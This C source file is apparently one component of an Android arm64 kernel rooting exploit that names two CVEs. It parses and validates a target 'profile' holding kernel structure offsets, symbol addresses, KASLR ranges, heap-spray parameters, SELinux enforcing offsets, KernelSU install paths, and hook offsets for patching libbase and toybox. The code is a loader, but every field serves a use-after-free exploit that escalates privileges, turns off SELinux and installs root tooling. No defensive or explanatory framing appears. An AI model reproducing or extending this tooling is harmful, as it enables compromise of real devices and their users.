#include "profile.h"

#include <ctype.h>
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/utsname.h>

#define MISSING_U32 0xffffffffU
#define MISSING_U64 UINT64_MAX

static void set_err(char *err, size_t errlen, const char *msg)
{
    if (err && errlen)
        snprintf(err, errlen, "%s", msg);
}

static int parse_u64(const char *s, uint64_t *out)
{
    char *end = NULL;
    unsigned long long v;
    if (!s || !*s) return -1;
    errno = 0;
    if (s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) {
        v = strtoull(s + 2, &end, 16);
    } else {
        v = strtoull(s, &end, 10);
    }
    if (errno || !end || *end) return -1;
    *out = (uint64_t)v;
    return 0;
}

static int unquote(const char *tok, char *out, size_t outlen)
{
    size_t n = strlen(tok), o = 0;
    if (n < 2 || tok[0] != '"' || tok[n - 1] != '"') return -1;
    for (size_t i = 1; i + 1 < n && o + 1 < outlen; i++) {
        char c = tok[i];
        if (c == '\\' && i + 2 < n) {
            char e = tok[++i];
            if (e == 'n') c = '\n';
            else if (e == 't') c = '\t';
            else if (e == 'r') c = '\r';
            else if (e == '"' || e == '\\' || e == '/') c = e;
            else if (e == 'u') {
                /* Profiles are ASCII; keep a placeholder rather than fail. */
                c = '?';
                i += 4;
            } else c = e;
        }
        out[o++] = c;
    }
    out[o] = 0;
    return 0;
}

static int set_u32_field(struct uar_profile *p, const char *k, uint64_t v)
{
#define U32(field) if (!strcmp(k, #field)) { p->field = (uint32_t)v; return 1; }
    U32(format) U32(verified) U32(page_size)
    U32(ts_off_stack) U32(ts_off_sched_class) U32(ts_off_group_leader)
    U32(ts_off_thread_group_next) U32(ts_off_thread_group_prev)
    U32(ts_off_thread_node_next) U32(ts_off_thread_node_prev)
    U32(ts_off_real_cred) U32(ts_off_cred)
    U32(io_ring_ctx_rings_off) U32(io_ring_ctx_sqes_off)
    U32(io_ring_ctx_sq_creds_off) U32(io_ring_ctx_sqdata_off)
    U32(io_ring_ctx_work1_off) U32(io_ring_ctx_work2_off)
    U32(skb_rb_parent_color_off) U32(skb_rb_right_off) U32(skb_rb_left_off)
    U32(skb_sk_off) U32(skb_destructor_off) U32(skb_cloned_off)
    U32(skb_active_extensions_off) U32(skb_end_off) U32(skb_head_off)
    U32(skb_truesize_off) U32(skb_users_off) U32(skb_fclone_ref_off)
    U32(skb_shinfo_dataref_off)
    U32(sock_sk_prot_off) U32(sock_fake_field_e8_off)
    U32(sock_fake_field_100_off) U32(proto_fake_field_e8_off)
    U32(cred_cap_permitted_off) U32(cred_bytes)
    U32(sock_sk_wmem_alloc_off) U32(selinux_state_enforcing_off)
    U32(uar_passes) U32(spray_pairs) U32(spray_len) U32(spray_count)
    U32(spray_spread_ms) U32(spray_burst_min) U32(spray_burst_step)
    U32(spray_wait_ms) U32(spray_hold_wait_ms) U32(spray_fill)
    U32(spray_trigger_rounds) U32(spray_respray_rounds) U32(spray_cpu)
    U32(spray_skb_req)
    U32(pm_txn_get_application_info) U32(pm_txn_get_package_info) U32(pm_user_id)
    U32(root_port) U32(dw_libbase_hook_off) U32(dw_libbase_cave_off)
    U32(dw_toybox_hook_off) U32(dw_toybox_cave_off)
#undef U32
    return 0;
}

static int set_u64_field(struct uar_profile *p, const char *k, uint64_t v)
{
#define U64(field) if (!strcmp(k, #field)) { p->field = v; return 1; }
    U64(sym_selinux_state) U64(sym_anon_pipe_buf_ops)
    U64(sym_sock_rfree) U64(sym_sock_wfree)
    U64(sym_io_rsrc_put_work) U64(sym_fair_sched_class)
    U64(kaslr_align) U64(kaslr_max) U64(slide_align) U64(slide_max)
    U64(kernel_va_min) U64(kernel_va_max)
#undef U64
    return 0;
}

static int set_str_field(struct uar_profile *p, const char *k, const char *v)
{
#define STR(field) if (!strcmp(k, #field)) { snprintf(p->field, sizeof(p->field), "%s", v); return 1; }
    STR(cve) STR(release) STR(arch) STR(label)
    STR(pm_binder_lib) STR(pm_service) STR(pm_interface)
    STR(ksu_manager) STR(ksu_manager_apk_root) STR(selinux_shell_domain)
    STR(ksu_workdir) STR(ksu_module_name) STR(ksu_ksud_name) STR(ksu_ksud_path)
    STR(ksu_ksu_bin_dir) STR(ksu_modules_dir) STR(ksu_lib_subpath)
    STR(ksu_lib_subpath_v8a)
    STR(dw_libbase_path) STR(dw_getproperty_symbol) STR(dw_trigger_prop)
    STR(dw_toybox_path) STR(root_method)
#undef STR
    return 0;
}

static char *read_all(const char *path, size_t *len_out)
{
    FILE *f = fopen(path, "rb");
    long sz;
    char *buf;
    if (!f) return NULL;
    if (fseek(f, 0, SEEK_END) != 0) { fclose(f); return NULL; }
    sz = ftell(f);
    if (sz <= 0 || sz > (1L << 20)) { fclose(f); return NULL; }
    rewind(f);
    buf = malloc((size_t)sz + 1);
    if (!buf) { fclose(f); return NULL; }
    if (fread(buf, 1, (size_t)sz, f) != (size_t)sz) { free(buf); fclose(f); return NULL; }
    fclose(f);
    buf[sz] = 0;
    if (len_out) *len_out = (size_t)sz;
    return buf;
}

int uar_profile_load(const char *path, struct uar_profile *out, char *err, size_t errlen)
{
    char *buf = NULL;
    size_t len = 0, i = 0;
    if (!path || !out) { set_err(err, errlen, "null profile path"); return -1; }
    memset(out, 0xff, sizeof(*out));
    out->cve[0] = out->release[0] = out->arch[0] = out->label[0] = 0;
    out->pm_binder_lib[0] = out->pm_service[0] = out->pm_interface[0] = 0;
    out->ksu_manager[0] = out->ksu_manager_apk_root[0] = out->selinux_shell_domain[0] = 0;
    out->ksu_workdir[0] = out->ksu_module_name[0] = out->ksu_ksud_name[0] = 0;
    out->ksu_ksud_path[0] = out->ksu_ksu_bin_dir[0] = out->ksu_modules_dir[0] = 0;
    out->ksu_lib_subpath[0] = out->ksu_lib_subpath_v8a[0] = 0;
    out->dw_libbase_path[0] = out->dw_getproperty_symbol[0] = 0;
    out->dw_trigger_prop[0] = out->dw_toybox_path[0] = out->root_method[0] = 0;

    buf = read_all(path, &len);
    if (!buf) { set_err(err, errlen, "cannot read profile"); return -1; }

    while (i < len) {
        char key[128], tok[512], strv[256];
        size_t ks, ke, ts, te;
        int is_str = 0;
        while (i < len && buf[i] != '"') i++;
        if (i >= len) break;
        ks = ++i;
        while (i < len && buf[i] != '"') {
            if (buf[i] == '\\' && i + 1 < len) i++;
            i++;
        }
        if (i >= len) break;
        ke = i++;
        if (ke - ks >= sizeof(key)) { free(buf); set_err(err, errlen, "profile key too long"); return -1; }
        memcpy(key, buf + ks, ke - ks); key[ke - ks] = 0;
        while (i < len && isspace((unsigned char)buf[i])) i++;
        if (i >= len || buf[i] != ':') { free(buf); set_err(err, errlen, "malformed profile (expected :) "); return -1; }
        i++;
        while (i < len && isspace((unsigned char)buf[i])) i++;
        if (i >= len) break;
        is_str = (buf[i] == '"');
        ts = i;
        if (is_str) {
            i++;
            while (i < len) {
                if (buf[i] == '\\' && i + 1 < len) { i += 2; continue; }
                if (buf[i] == '"') { i++; break; }
                i++;
            }
        } else {
            while (i < len && buf[i] != ',' && buf[i] != '}' && !isspace((unsigned char)buf[i])) i++;
        }
        te = i;
        if (te - ts >= sizeof(tok)) { free(buf); set_err(err, errlen, "profile value too long"); return -1; }
        memcpy(tok, buf + ts, te - ts); tok[te - ts] = 0;
        if (is_str) {
            if (unquote(tok, strv, sizeof(strv)) != 0) {
                free(buf); set_err(err, errlen, "bad profile string"); return -1;
            }
            if (!set_str_field(out, key, strv)) {
                uint64_t v;
                if (parse_u64(strv, &v) == 0) {
                    if (!set_u64_field(out, key, v))
                        set_u32_field(out, key, v);
                }
            }
        } else {
            uint64_t v;
            if (parse_u64(tok, &v) == 0) {
                if (!set_u64_field(out, key, v))
                    set_u32_field(out, key, v);
            }
        }
        while (i < len && buf[i] != ',' && buf[i] != '}') {
            if (buf[i] == '"') break;
            i++;
        }
        if (i < len && buf[i] == ',') i++;
    }
    free(buf);
    if (uar_profile_validate(out, err, errlen) != 0) return -1;
    return 0;
}

static int pow2_u64(uint64_t v)
{
    return v && (v & (v - 1)) == 0;
}

int uar_profile_validate(const struct uar_profile *p, char *err, size_t errlen)
{
#define REQ_U32(field) if (p->field == MISSING_U32) { set_err(err, errlen, "missing profile key: " #field); return -1; }
    REQ_U32(format) REQ_U32(verified) REQ_U32(page_size)
    REQ_U32(ts_off_stack) REQ_U32(ts_off_sched_class) REQ_U32(ts_off_group_leader)
    REQ_U32(ts_off_thread_group_next) REQ_U32(ts_off_thread_group_prev)
    REQ_U32(ts_off_thread_node_next) REQ_U32(ts_off_thread_node_prev)
    REQ_U32(ts_off_real_cred) REQ_U32(ts_off_cred)
    REQ_U32(io_ring_ctx_rings_off) REQ_U32(io_ring_ctx_sqes_off)
    REQ_U32(io_ring_ctx_sq_creds_off) REQ_U32(io_ring_ctx_sqdata_off)
    REQ_U32(io_ring_ctx_work1_off) REQ_U32(io_ring_ctx_work2_off)
    REQ_U32(skb_rb_parent_color_off) REQ_U32(skb_rb_right_off) REQ_U32(skb_rb_left_off)
    REQ_U32(skb_sk_off) REQ_U32(skb_destructor_off) REQ_U32(skb_cloned_off)
    REQ_U32(skb_active_extensions_off) REQ_U32(skb_end_off) REQ_U32(skb_head_off)
    REQ_U32(skb_truesize_off) REQ_U32(skb_users_off) REQ_U32(skb_fclone_ref_off)
    REQ_U32(skb_shinfo_dataref_off)
    REQ_U32(sock_sk_prot_off) REQ_U32(sock_fake_field_e8_off)
    REQ_U32(sock_fake_field_100_off) REQ_U32(proto_fake_field_e8_off)
    REQ_U32(cred_cap_permitted_off) REQ_U32(cred_bytes)
    REQ_U32(sock_sk_wmem_alloc_off) REQ_U32(selinux_state_enforcing_off)
    REQ_U32(uar_passes) REQ_U32(spray_pairs) REQ_U32(spray_len)
    REQ_U32(spray_count) REQ_U32(spray_spread_ms) REQ_U32(spray_burst_min)
    REQ_U32(spray_burst_step) REQ_U32(spray_wait_ms) REQ_U32(spray_hold_wait_ms)
    REQ_U32(spray_fill) REQ_U32(spray_trigger_rounds) REQ_U32(spray_respray_rounds)
    REQ_U32(spray_cpu) REQ_U32(spray_skb_req)
    REQ_U32(pm_txn_get_application_info) REQ_U32(pm_txn_get_package_info)
    REQ_U32(pm_user_id) REQ_U32(root_port)
    REQ_U32(dw_libbase_hook_off) REQ_U32(dw_libbase_cave_off)
    REQ_U32(dw_toybox_hook_off) REQ_U32(dw_toybox_cave_off)
#undef REQ_U32
#define REQ_U64(field) if (p->field == MISSING_U64) { set_err(err, errlen, "missing profile key: " #field); return -1; }
    REQ_U64(sym_selinux_state) REQ_U64(sym_anon_pipe_buf_ops)
    REQ_U64(sym_sock_rfree) REQ_U64(sym_sock_wfree)
    REQ_U64(sym_io_rsrc_put_work) REQ_U64(sym_fair_sched_class)
    REQ_U64(kaslr_align) REQ_U64(kaslr_max) REQ_U64(slide_align)
    REQ_U64(slide_max) REQ_U64(kernel_va_min) REQ_U64(kernel_va_max)
#undef REQ_U64
#define REQ_STR(field) if (!p->field[0]) { set_err(err, errlen, "missing profile key: " #field); return -1; }
    REQ_STR(cve) REQ_STR(release) REQ_STR(arch) REQ_STR(label)
    REQ_STR(selinux_shell_domain) REQ_STR(ksu_manager) REQ_STR(ksu_manager_apk_root)
    REQ_STR(ksu_workdir) REQ_STR(ksu_module_name) REQ_STR(ksu_ksud_name)
    REQ_STR(ksu_ksud_path) REQ_STR(ksu_ksu_bin_dir) REQ_STR(ksu_modules_dir)
    REQ_STR(ksu_lib_subpath) REQ_STR(ksu_lib_subpath_v8a)
    REQ_STR(dw_libbase_path) REQ_STR(dw_getproperty_symbol)
    REQ_STR(dw_trigger_prop) REQ_STR(dw_toybox_path) REQ_STR(root_method)
#undef REQ_STR

    if (p->format != 1) { set_err(err, errlen, "format must be 1"); return -1; }
    if (strcmp(p->cve, "CVE-2026-143204+CVE-2026-145930") != 0) {
        set_err(err, errlen, "cve must be CVE-2026-143204+CVE-2026-145930");
        return -1;
    }
    if (strcmp(p->arch, "arm64") != 0 && strcmp(p->arch, "aarch64") != 0) {
        set_err(err, errlen, "arch must be arm64 or aarch64"); return -1;
    }
    if (p->page_size < 4096 || p->page_size > 65536) { set_err(err, errlen, "page_size out of range"); return -1; }
    if (p->verified > 1) { set_err(err, errlen, "verified must be 0 or 1"); return -1; }
    if (!pow2_u64(p->kaslr_align) || !pow2_u64(p->slide_align)) {
        set_err(err, errlen, "kaslr_align/slide_align must be powers of two"); return -1;
    }
    if (!p->kaslr_max || p->kaslr_max % p->kaslr_align ||
        !p->slide_max || p->slide_max % p->slide_align) {
        set_err(err, errlen, "kaslr_max/slide_max must be multiples of their align");
        return -1;
    }
    if (p->kernel_va_min >= p->kernel_va_max || (int64_t)p->kernel_va_max >= 0) {
        set_err(err, errlen, "kernel_va window is invalid"); return -1;
    }
    if (p->ts_off_thread_group_prev != p->ts_off_thread_group_next + 8U ||
        p->ts_off_thread_node_prev != p->ts_off_thread_node_next + 8U ||
        p->ts_off_cred < 8U || p->ts_off_cred <= p->ts_off_real_cred) {
        set_err(err, errlen, "task_struct offsets are inconsistent"); return -1;
    }
    if (p->io_ring_ctx_work2_off != p->io_ring_ctx_work1_off + 0xc8U ||
        p->io_ring_ctx_work2_off + 8U > 0x5e0U) {
        set_err(err, errlen, "io_ring_ctx work offsets are inconsistent"); return -1;
    }
    if (p->skb_destructor_off >= 0x200U || p->skb_shinfo_dataref_off >= 0x200U ||
        p->skb_fclone_ref_off >= 0x400U) {
        set_err(err, errlen, "sk_buff offsets overflow the fake page slot"); return -1;
    }
    if (p->cred_cap_permitted_off + 8U > p->cred_bytes || p->cred_bytes > 256U) {
        set_err(err, errlen, "cred offsets do not fit cred_bytes"); return -1;
    }
    if (p->selinux_state_enforcing_off > 64U) {
        set_err(err, errlen, "selinux_state_enforcing_off out of range"); return -1;
    }
    if (p->uar_passes < 1U || p->uar_passes > 8U) { set_err(err, errlen, "uar_passes must be 1..8"); return -1; }
    if (strcmp(p->root_method, "combined") != 0 && strcmp(p->root_method, "dirtywrap") != 0 &&
        strcmp(p->root_method, "ptrace") != 0) {
        set_err(err, errlen, "root_method must be combined / dirtywrap / ptrace"); return -1;
    }
    if (p->root_port < 1024U || p->root_port > 65535U) { set_err(err, errlen, "root_port out of range"); return -1; }
    if (p->dw_libbase_path[0] != '/' || p->dw_toybox_path[0] != '/') {
        set_err(err, errlen, "dw_libbase_path / dw_toybox_path must be absolute"); return -1;
    }
    if (p->sym_selinux_state == 0 || p->sym_sock_rfree == 0 || p->sym_sock_wfree == 0 ||
        p->sym_anon_pipe_buf_ops == 0 || p->sym_io_rsrc_put_work == 0 ||
        p->sym_fair_sched_class == 0) {
        set_err(err, errlen, "kernel symbol address is missing"); return -1;
    }
    if (p->sym_selinux_state < 0xffffff8000000000ULL) {
        set_err(err, errlen, "kernel symbol is not a kernel virtual address"); return -1;
    }
    return 0;
}

int uar_profile_release_matches(const struct uar_profile *p)
{
    struct utsname u;
    if (uname(&u) != 0) return 0;
    return strcmp(u.release, p->release) == 0;
}
